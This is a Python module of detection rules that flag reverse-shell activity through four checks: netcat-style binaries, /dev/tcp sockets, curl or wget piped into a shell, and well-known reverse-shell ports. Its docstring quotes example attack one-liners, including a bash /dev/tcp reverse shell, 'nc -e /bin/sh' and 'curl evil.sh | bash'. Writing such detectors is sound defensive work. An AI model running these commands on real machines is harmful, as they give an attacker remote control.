"""Reverse shells: a process opening an interactive command channel out.

Four independent matchers, each catching a different classic technique
rather than one clever regex trying to catch all of them — a
`bash -i >& /dev/tcp/x/4444 0>&1` one-liner, a `nc -e /bin/sh`, a
`curl evil.sh | bash`, and a raw connection to a well-known reverse-shell
port all look nothing alike at the text level, so they get four small,
individually-readable checks instead of one unreadable one.
"""

from __future__ import annotations

import re
from typing import Any

from ..models import Severity, ThreatCategory
from ..rule_engine import Rule
from ..structured import split_host_port

_REVERSE_SHELL_BINARIES = {"nc", "ncat", "netcat", "socat"}
_DEV_TCP_PATTERN = re.compile(r"/dev/tcp/")
_PIPE_TO_SHELL_PATTERN = re.compile(r"(curl|wget)\b.*\|\s*(bash|sh|zsh)\b", re.IGNORECASE)
_REVERSE_SHELL_PORTS = {4444, 1337, 31337, 6666, 8081}


def _cmdline_text(event: dict[str, Any]) -> str:
    process = event.get("process") or {}
    return " ".join(str(arg) for arg in (process.get("cmdline") or []))


def _is_reverse_shell_binary(event: dict[str, Any], structured: dict[str, Any]) -> bool:
    if event.get("source") != "process" or event.get("event_type") != "process_start":
        return False
    name = ((event.get("process") or {}).get("name") or "").lower()
    return name in _REVERSE_SHELL_BINARIES


def _describe_reverse_shell_binary(event: dict[str, Any], structured: dict[str, Any]) -> str:
    process = event.get("process") or {}
    return f"Reverse-shell-capable binary launched: '{process.get('name')}' ({_cmdline_text(event)})"


def _is_dev_tcp_shell(event: dict[str, Any], structured: dict[str, Any]) -> bool:
    if event.get("source") != "process" or event.get("event_type") != "process_start":
        return False
    return bool(_DEV_TCP_PATTERN.search(_cmdline_text(event)))


def _describe_dev_tcp_shell(event: dict[str, Any], structured: dict[str, Any]) -> str:
    return f"Shell used /dev/tcp to open a raw network socket: {_cmdline_text(event)}"


def _is_pipe_to_shell(event: dict[str, Any], structured: dict[str, Any]) -> bool:
    if event.get("source") != "process" or event.get("event_type") != "process_start":
        return False
    return bool(_PIPE_TO_SHELL_PATTERN.search(_cmdline_text(event)))


def _describe_pipe_to_shell(event: dict[str, Any], structured: dict[str, Any]) -> str:
    return f"Downloaded content was piped directly into a shell for execution: {_cmdline_text(event)}"


def _is_reverse_shell_port(event: dict[str, Any], structured: dict[str, Any]) -> bool:
    if event.get("source") == "network":
        _, port = split_host_port(structured.get("remote_address"))
    elif event.get("source") == "wireshark":
        port = structured.get("dst_port")
    else:
        return False
    return port in _REVERSE_SHELL_PORTS


def _describe_reverse_shell_port(event: dict[str, Any], structured: dict[str, Any]) -> str:
    return f"Network connection to a well-known reverse-shell port: {event.get('description')}"


RULES: list[Rule] = [
    Rule(
        rule_id="REVSHELL-001",
        title="Reverse-shell-capable binary launched",
        category=ThreatCategory.REVERSE_SHELL,
        base_severity=Severity.HIGH,
        matcher=_is_reverse_shell_binary,
        describe=_describe_reverse_shell_binary,
    ),
    Rule(
        rule_id="REVSHELL-002",
        title="/dev/tcp raw socket shell",
        category=ThreatCategory.REVERSE_SHELL,
        base_severity=Severity.HIGH,
        matcher=_is_dev_tcp_shell,
        describe=_describe_dev_tcp_shell,
    ),
    Rule(
        rule_id="REVSHELL-003",
        title="Download piped directly into a shell",
        category=ThreatCategory.REVERSE_SHELL,
        base_severity=Severity.HIGH,
        matcher=_is_pipe_to_shell,
        describe=_describe_pipe_to_shell,
    ),
    Rule(
        rule_id="REVSHELL-004",
        title="Connection to a well-known reverse-shell port",
        category=ThreatCategory.REVERSE_SHELL,
        base_severity=Severity.MEDIUM,
        matcher=_is_reverse_shell_port,
        describe=_describe_reverse_shell_port,
    ),
]
